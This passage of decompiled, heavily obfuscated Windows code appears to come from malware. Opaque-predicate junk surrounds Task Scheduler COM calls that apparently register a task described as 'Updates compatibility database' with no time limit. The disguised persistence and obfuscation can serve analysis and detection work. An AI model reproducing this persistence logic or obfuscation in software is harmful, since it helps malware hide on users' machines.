                    if (local_168 != 0) {
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xfd566513;
                      uVar12 = uVar9 + 0xd040bd35;
                      local_5c4 = (uVar12 + (uVar9 ^ uVar12) * -0x2fbf42cb >> 4 & 1) == 0;
                      if (!(bool)local_5c4) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_5c0 = 0;
                      }
                      local_5bc = ((uVar8 ^ (uint)&local_759 ^ 0xe14e6258) * 0x1e29e980 >> 0x14 & 1)
                                  == 0;
                      if (!(bool)local_5bc) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_5b8 = 0;
                      }
                      uVar9 = (uVar8 ^ (uint)&local_759 ^ 0x530f55d3) * 0x324fb233;
                      local_5b4 = (uVar9 >> 0xe & 1) == 0;
                      uVar9 = CONCAT31((uint3)(uVar9 >> 0x15),local_5b4);
                      if (!(bool)local_5b4) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_5b0 = 0;
                        uVar9 = uVar8;
                      }
                      (*DAT_1400ab508)(local_168,uVar9);
                    }
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x2a2d954e;
                    uVar12 = uVar9 + 0x9ca5cda8;
                    local_5ac = (uVar12 + (uVar9 ^ uVar12) * -0x635a3257 >> 0x1a & 1) == 0;
                    if (!(bool)local_5ac) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_5a8 = 0;
                    }
                  }
                  else {
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x816cf32a;
                    uVar12 = uVar9 + 0xd15b29b8;
                    local_614 = (uVar12 + (uVar9 ^ uVar12) * -0x2ea4d647 >> 0x1b & 1) == 0;
                    if (!(bool)local_614) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_610 = 0;
                    }
                    local_60c = ((uVar8 ^ (uint)&local_759 ^ 0xfbbe76c3) * -0x6fbbe580 >> 0x15 & 1)
                                == 0;
                    if (!(bool)local_60c) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_608 = 0;
                    }
                    if (local_210 == (longlong *)0x0) goto LAB_1400612ec;
                  }
                  local_5a4 = ((uVar8 ^ (uint)&local_759 ^ 0x9a6755e6) * 0x6535080 >> 0x15 & 1) == 0
                  ;
                  if (!(bool)local_5a4) {
                    uVar9 = 0;
                    do {
                      uVar9 = uVar9 + 1;
                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                    local_5a0 = 0;
                  }
                  if (local_1f8 != 0) {
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x5e6ab534;
                    local_59c = ((uVar9 * 0x51ab8280 ^ uVar9 * -0x6f5ca8fb >> 0xd) >> 0xe & 1) == 0;
                    if (!(bool)local_59c) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_598 = 0;
                    }
                    local_594 = ((uVar8 ^ (uint)&local_759 ^ 0xb673b393) * 0x29d54039 >> 0x10 & 1)
                                == 0;
                    if (!(bool)local_594) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_590 = 0;
                    }
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x97034bba;
                    uVar12 = uVar9 + 0xe9b12e0e;
                    local_58c = (uVar12 + (uVar9 ^ uVar12) * -0x164ed1f1 >> 0x19 & 1) == 0;
                    if (!(bool)local_58c) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_588 = 0;
                    }
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x51dd9a43;
                    uVar12 = uVar9 * 0x128961ab;
                    local_584 = ((uVar9 * 0x44b0d580 ^ uVar12 >> 0xd) >> 9 & 1) == 0;
                    uVar9 = CONCAT31((uint3)(uVar12 >> 0x15),local_584);
                    if (!(bool)local_584) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_580 = 0;
                      uVar9 = uVar8;
                    }
                    (*DAT_1400ab508)(local_1f8,uVar9);
                  }
                  local_57c = (((uVar8 ^ (uint)&local_759) + 0x29587117 ^ 0x870cbc89) * -0x59930800
                               >> 0x13 & 1) == 0;
                  if (!(bool)local_57c) {
                    uVar9 = 0;
                    do {
                      uVar9 = uVar9 + 1;
                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                    local_578 = 0;
                  }
                  if (-1 < local_754) {
                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0x85b82a1f;
                    local_574 = ((uVar9 * 0x6db28880 ^ uVar9 * 0x38db6511 >> 0xd) >> 7 & 1) == 0;
                    if (!(bool)local_574) {
                      uVar9 = 0;
                      do {
                        uVar9 = uVar9 + 1;
                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                      local_570 = 0;
                    }
                    if (local_210 != (longlong *)0x0) {
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xa10565c0;
                      uVar12 = uVar9 + 0xb2890813;
                      local_564 = (uVar12 + (uVar9 ^ uVar12) * -0x4d76f7ed >> 7 & 1) == 0;
                      if (!(bool)local_564) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_560 = 0;
                      }
                      local_55c = (((uVar8 ^ (uint)&local_759) + 0x7a5496b8 ^ 0xdae1a7ff) *
                                   -0x5f4aceb9 >> 0x17 & 1) == 0;
                      if (!(bool)local_55c) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_558 = 0;
                      }
                      local_554 = (((uVar8 ^ (uint)&local_759) + 0x5af5a5d0 ^ 0x538658c3) *
                                   -0x60176800 >> 0x14 & 1) == 0;
                      if (!(bool)local_554) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_550 = 0;
                      }
                      local_54c = ((uVar8 ^ (uint)&local_759 ^ 0x38a7ace7) * -0x29d14780 >> 0x19 & 1
                                  ) == 0;
                      if (!(bool)local_54c) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_548 = 0;
                      }
                      local_544 = ((uVar8 ^ (uint)&local_759 ^ 0x760cca3b) * 0x3e949280 >> 0x1c & 1)
                                  == 0;
                      if (!(bool)local_544) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_540 = 0;
                      }
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb7b5f7c9;
                      uVar12 = uVar9 + 0xb1837f11;
                      local_53c = (uVar12 + (uVar9 ^ uVar12) * -0x4e7c80ef >> 0x10 & 1) == 0;
                      if (!(bool)local_53c) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_538 = 0;
                      }
                      local_754 = (**(code **)(*local_230 + 0x48))(local_230,0,&local_240);
                      local_534 = (((uVar8 ^ (uint)&local_759) + 0xd771e59 ^ 0xa013f294) *
                                   0x27666800 >> 0x13 & 1) == 0;
                      if (!(bool)local_534) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_530 = 0;
                      }
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xefe9fbec;
                      uVar12 = uVar9 + 0x34dc831c;
                      local_52c = (uVar12 + (uVar9 ^ uVar12) * 0x34dc831d >> 8 & 1) == 0;
                      if (!(bool)local_52c) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_528 = 0;
                      }
                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x8539daba;
                      uVar12 = uVar9 + 0x724e762;
                      local_524 = (uVar12 + (uVar9 ^ uVar12) * 0x724e763 >> 8 & 1) == 0;
                      if (!(bool)local_524) {
                        uVar9 = 0;
                        do {
                          uVar9 = uVar9 + 1;
                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                        local_520 = 0;
                      }
                      if (-1 < local_754) {
                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb247e3e1;
                        local_51c = ((uVar9 * -0x2c82ec80 ^ uVar9 * -0xc5905d9 >> 0xd) >> 0xb & 1)
                                    == 0;
                        if (!(bool)local_51c) {
                          uVar9 = 0;
                          do {
                            uVar9 = uVar9 + 1;
                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                          local_518 = 0;
                        }
                        if (local_240 != (longlong *)0x0) {
                          local_50c = (((uVar8 ^ (uint)&local_759) + 0x8ea511d5 ^ 0xb37e4c5b) *
                                       0x3ddb5d8f >> 0x1d & 1) == 0;
                          if (!(bool)local_50c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_508 = 0;
                          }
                          local_504 = (((uVar8 ^ (uint)&local_759) + 0xb60398c8 ^ 0x94356353) *
                                       0x2236fb9b >> 0x15 & 1) == 0;
                          if (!(bool)local_504) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_500 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x14fd592e;
                          uVar12 = uVar9 + 0x66ff5a74;
                          local_4fc = (uVar12 + (uVar9 ^ uVar12) * 0x66ff5a75 >> 0x10 & 1) == 0;
                          if (!(bool)local_4fc) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_4f8 = 0;
                          }
                          local_754 = (**(code **)(*local_240 + 0x38))(local_240,&local_1c8);
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x779063de;
                          uVar12 = uVar9 + 0x7dfa04fa;
                          local_4f4 = (uVar12 + (uVar9 ^ uVar12) * 0x7dfa04fb >> 0x1e & 1) == 0;
                          if (!(bool)local_4f4) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_4f0 = 0;
                          }
                          if (-1 < local_754) {
                            local_4ec = (((uVar8 ^ (uint)&local_759) + 0xfc2f7ab6 ^ 0x4ac9c3aa) *
                                         0x35c8e800 >> 0x16 & 1) == 0;
                            if (!(bool)local_4ec) {
                              uVar9 = 0;
                              do {
                                uVar9 = uVar9 + 1;
                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                              local_4e8 = 0;
                            }
                            local_4e4 = -1 < (int)(((uVar8 ^ (uint)&local_759) + 0x2021f8ec ^
                                                   0x922c2269) * -0x4df2257b);
                            if (!(bool)local_4e4) {
                              uVar9 = 0;
                              do {
                                uVar9 = uVar9 + 1;
                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                              local_4e0 = 0;
                            }
                            if (local_1c8 != (longlong *)0x0) {
                              pWVar11 = (LPCWSTR)str_14006ae70() /* "Updates compatibility database" */;
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0x13f72eeb;
                              uVar12 = uVar9 + 0xb69a82be;
                              local_4dc = (uVar12 + (uVar9 ^ uVar12) * -0x49657d41 >> 0xb & 1) == 0;
                              if (!(bool)local_4dc) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_4d8 = 0;
                              }
                              local_4d4 = (((uVar8 ^ (uint)&local_759) + 0x43c81ff5 ^ 0xafb97ba3) *
                                           -0x74dd4800 >> 0x1e & 1) == 0;
                              if (!(bool)local_4d4) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_4d0 = 0;
                              }
                              local_170 = FUN_14006ade0(DAT_1400ab4f0,pWVar11);
                              local_4cc = ((uVar8 ^ (uint)&local_759 ^ 0x6a32d91f) * 0x73876431 >>
                                           0x13 & 1) == 0;
                              if (!(bool)local_4cc) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_4c8 = 0;
                              }
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1770dfff;
                              uVar12 = uVar9 + 0x7a4e9011;
                              local_4c4 = (uVar12 + (uVar9 ^ uVar12) * 0x7a4e9011 >> 0x15 & 1) == 0;
                              if (!(bool)local_4c4) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_4c0 = 0;
                              }
                              if (local_170 != 0) {
                                local_4bc = (((uVar8 ^ (uint)&local_759) + 0xb0f845d1 ^ 0x341ae3c6)
                                             * -0x7b1d59e9 >> 0x15 & 1) == 0;
                                if (!(bool)local_4bc) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_4b8 = 0;
                                }
                                local_4b4 = (((uVar8 ^ (uint)&local_759) + 0x2f73c1f7 ^ 0x32351be3)
                                             * 0x36d0a800 >> 0x14 & 1) == 0;
                                if (!(bool)local_4b4) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_4b0 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x499914a;
                                uVar12 = uVar9 + 0x9545d865;
                                local_4ac = (uVar12 + (uVar9 ^ uVar12) * -0x6aba279b >> 0x11 & 1) ==
                                            0;
                                if (!(bool)local_4ac) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_4a8 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x51861c24;
                                uVar12 = uVar9 + 0x597bea49;
                                local_4a4 = (uVar12 + (uVar9 ^ uVar12) * 0x597bea49 >> 2 & 1) == 0;
                                if (!(bool)local_4a4) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_4a0 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x4533a703;
                                uVar12 = uVar9 + 0x148f3385;
                                local_49c = (uVar12 + (uVar9 ^ uVar12) * 0x148f3385 >> 0x1c & 1) ==
                                            0;
                                if (!(bool)local_49c) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_498 = 0;
                                }
                                local_494 = (((uVar8 ^ (uint)&local_759) + 0xcd04b31 ^ 0xadeeda60) *
                                             -0x5ec16eaf >> 0x15 & 1) == 0;
                                if (!(bool)local_494) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_490 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe332aa5f;
                                uVar12 = uVar9 + 0x61b63b57;
                                local_48c = (uVar12 + (uVar9 ^ uVar12) * 0x61b63b57 >> 6 & 1) == 0;
                                if (!(bool)local_48c) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_488 = 0;
                                }
                                local_484 = (((uVar8 ^ (uint)&local_759) + 0xeba00480 ^ 0x29a34629)
                                             * 0x1a154800 >> 0x17 & 1) == 0;
                                if (!(bool)local_484) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_480 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x6849b5cd;
                                uVar12 = uVar9 + 0x54acb9d8;
                                local_47c = (uVar12 + (uVar9 ^ uVar12) * 0x54acb9d9 >> 0x1d & 1) ==
                                            0;
                                if (!(bool)local_47c) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_478 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x4f19d72;
                                uVar12 = uVar9 + 0x13c72b9c;
                                iVar10 = (uVar9 ^ uVar12) * 0x13c72b9d;
                                local_474 = (uVar12 + iVar10 >> 0x11 & 1) == 0;
                                uVar9 = CONCAT31((int3)((uint)iVar10 >> 8),local_474);
                                if (!(bool)local_474) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_470 = 0;
                                  uVar9 = uVar8;
                                }
                                (**(code **)(*local_1c8 + 0x40))(local_1c8,local_170,uVar9);
                                (*DAT_1400ab508)(local_170);
                              }
                              local_46c = (((uVar8 ^ (uint)&local_759) + 0x4845a237 ^ 0xaa3c07a0) *
                                           -0x32d34800 >> 0x15 & 1) == 0;
                              if (!(bool)local_46c) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_468 = 0;
                              }
                              FUN_14006aec0((longlong *)&local_1c8);
                            }
                          }
                          local_464 = (((uVar8 ^ (uint)&local_759) + 0xe72208dc ^ 0x3e6a4464) *
                                       0x4265c800 >> 0x15 & 1) == 0;
                          if (!(bool)local_464) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_460 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x24eea89d;
                          local_45c = ((uVar9 * -0x46b82f80 ^ uVar9 * -0x7a8d705f >> 0xd) >> 0x10 &
                                      1) == 0;
                          if (!(bool)local_45c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_458 = 0;
                          }
                          local_454 = (((uVar8 ^ (uint)&local_759) + 0xad17f110 ^ 0xfb69e79d) *
                                       -0xf4b9800 >> 0x15 & 1) == 0;
                          if (!(bool)local_454) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_450 = 0;
                          }
                          local_754 = (**(code **)(*local_240 + 0x58))(local_240,&local_248);
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x76a89a82;
                          uVar12 = uVar9 + 0x3e008b34;
                          local_44c = (uVar12 + (uVar9 ^ uVar12) * 0x3e008b35 >> 0x11 & 1) == 0;
                          if (!(bool)local_44c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_448 = 0;
                          }
                          local_444 = (((uVar8 ^ (uint)&local_759) + 0x35844010 ^ 0x23746a99) *
                                       -0x7eabb800 >> 0x13 & 1) == 0;
                          if (!(bool)local_444) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_440 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb0f97df4;
                          uVar12 = uVar9 + 0xfe382689;
                          local_43c = (uVar12 + (uVar9 ^ uVar12) * -0x1c7d977 >> 0x13 & 1) == 0;
                          if (!(bool)local_43c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_438 = 0;
                          }
                          local_434 = ((uVar8 ^ (uint)&local_759 ^ 0xaf077bab) * -0x72212e80 >> 0x18
                                      & 1) == 0;
                          if (!(bool)local_434) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_430 = 0;
                          }
                          if (-1 < local_754) {
                            uVar9 = uVar8 ^ (uint)&local_759 ^ 0xeb6c283c;
                            uVar12 = uVar9 + 0x81ac95b1;
                            local_42c = (uVar12 + (uVar9 ^ uVar12) * -0x7e536a4f >> 0x1a & 1) == 0;
                            if (!(bool)local_42c) {
                              uVar9 = 0;
                              do {
                                uVar9 = uVar9 + 1;
                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                              local_428 = 0;
                            }
                            local_424 = (((uVar8 ^ (uint)&local_759) + 0x92bdcbb6 ^ 0xc45452) *
                                         -0x6d86601b >> 0x17 & 1) == 0;
                            if (!(bool)local_424) {
                              uVar9 = 0;
                              do {
                                uVar9 = uVar9 + 1;
                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                              local_420 = 0;
                            }
                            if (local_248 != (longlong *)0x0) {
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0x7366f1f2;
                              uVar12 = uVar9 + 0x2f842196;
                              local_41c = (uVar12 + (uVar9 ^ uVar12) * 0x2f842197 >> 0x15 & 1) == 0;
                              if (!(bool)local_41c) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_418 = 0;
                              }
                              (**(code **)(*local_248 + 0xb0))(local_248,0xffff);
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0x7aa4ea47;
                              uVar12 = uVar9 + 0x6bcf39e5;
                              local_414 = (uVar12 + (uVar9 ^ uVar12) * 0x6bcf39e5 >> 0x10 & 1) == 0;
                              if (!(bool)local_414) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_410 = 0;
                              }
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0xd7f285c2;
                              uVar12 = uVar9 + 0xccce9ae9;
                              local_40c = (uVar12 + (uVar9 ^ uVar12) * -0x33316517 >> 0x12 & 1) == 0
                              ;
                              if (!(bool)local_40c) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_408 = 0;
                              }
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0xc10074a6;
                              uVar12 = uVar9 + 0xbe1712be;
                              local_404 = (uVar12 + (uVar9 ^ uVar12) * -0x41e8ed41 >> 0x10 & 1) == 0
                              ;
                              if (!(bool)local_404) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_400 = 0;
                              }
                              (**(code **)(*local_248 + 0x90))(local_248,0);
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0x728f09b2;
                              local_3fc = ((uVar9 * -0x5ef0bc80 ^ uVar9 * -0x12bde179 >> 0xd) >> 0xf
                                          & 1) == 0;
                              if (!(bool)local_3fc) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_3f8 = 0;
                              }
                              local_3f4 = ((uVar8 ^ (uint)&local_759 ^ 0xcab06d05) * -0x448a4380 >>
                                           0x1a & 1) == 0;
                              if (!(bool)local_3f4) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_3f0 = 0;
                              }
                              local_3ec = (((uVar8 ^ (uint)&local_759) + 0x787ef099 ^ 0xf3b8a489) *
                                           0x32a08800 >> 0x15 & 1) == 0;
                              if (!(bool)local_3ec) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_3e8 = 0;
                              }
                              (**(code **)(*local_248 + 0x80))(local_248,0);
                              local_3e4 = (((uVar8 ^ (uint)&local_759) + 0xb0979174 ^ 0xced8ef5) *
                                           -0x4385e07f >> 0x1a & 1) == 0;
                              if (!(bool)local_3e4) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_3e0 = 0;
                              }
                              (**(code **)(*local_248 + 0xa0))(local_248,0);
                              (**(code **)(*local_248 + 0x70))(local_248,2);
                              local_178 = FUN_14006ade0(DAT_1400ab4f0,L"PT0S");
                              if (local_178 != 0) {
                                local_3dc = ((uVar8 ^ (uint)&local_759 ^ 0x69af595e) * -0x1d41b780
                                             >> 0x19 & 1) == 0;
                                if (!(bool)local_3dc) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3d8 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x4a02b922;
                                local_3d4 = ((uVar9 * -0x14c66e80 ^ uVar9 * 0x25d67323 >> 0xd) >>
                                             0xc & 1) == 0;
                                if (!(bool)local_3d4) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3d0 = 0;
                                }
                                local_3cc = ((uVar8 ^ (uint)&local_759 ^ 0xc895a969) * -0x5c5c9f0f
                                             >> 0xd & 1) == 0;
                                if (!(bool)local_3cc) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3c8 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0xc63f65d2;
                                local_3c4 = ((uVar9 * -0x5e497680 ^ uVar9 * 0x2f436d13 >> 0xd) >>
                                             0xb & 1) == 0;
                                if (!(bool)local_3c4) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3c0 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x980eb7b1;
                                uVar12 = uVar9 + 0xdc57e140;
                                iVar10 = (uVar9 ^ uVar12) * -0x23a81ebf;
                                local_3bc = (uVar12 + iVar10 >> 0x19 & 1) == 0;
                                uVar9 = CONCAT31((int3)((uint)iVar10 >> 8),local_3bc);
                                if (!(bool)local_3bc) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3b8 = 0;
                                  uVar9 = uVar8;
                                }
                                (**(code **)(*local_248 + 0xe0))(local_248,local_178,uVar9);
                                local_3b4 = (((uVar8 ^ (uint)&local_759) + 0xaf4ad4b5 ^ 0x5763e039)
                                             * 0x49a46800 >> 0x1a & 1) == 0;
                                if (!(bool)local_3b4) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3b0 = 0;
                                }
                                local_3ac = (((uVar8 ^ (uint)&local_759) + 0x85b7dc98 ^ 0xb64025a7)
                                             * -0x40360800 >> 0x1a & 1) == 0;
                                if (!(bool)local_3ac) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3a8 = 0;
                                }
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x92375ec4;
                                uVar12 = uVar9 + 0xcb3eafae;
                                local_3a4 = (uVar12 + (uVar9 ^ uVar12) * -0x34c15051 >> 0x15 & 1) ==
                                            0;
                                if (!(bool)local_3a4) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_3a0 = 0;
                                }
                                (*DAT_1400ab508)(local_178);
                              }
                              FUN_14006af00((longlong *)&local_248);
                            }
                          }
                          local_39c = ((uVar8 ^ (uint)&local_759 ^ 0x2a6872be) * 0x2d00c80 >> 0x1d &
                                      1) == 0;
                          if (!(bool)local_39c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_398 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xbc6cf6a2;
                          uVar12 = uVar9 + 0x821a740e;
                          local_394 = (uVar12 + (uVar9 ^ uVar12) * -0x7de58bf1 >> 0x1d & 1) == 0;
                          if (!(bool)local_394) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_390 = 0;
                          }
                          local_38c = ((uVar8 ^ (uint)&local_759 ^ 0x890dc36e) * -0x21a82379 >> 0x12
                                      & 1) == 0;
                          if (!(bool)local_38c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_388 = 0;
                          }
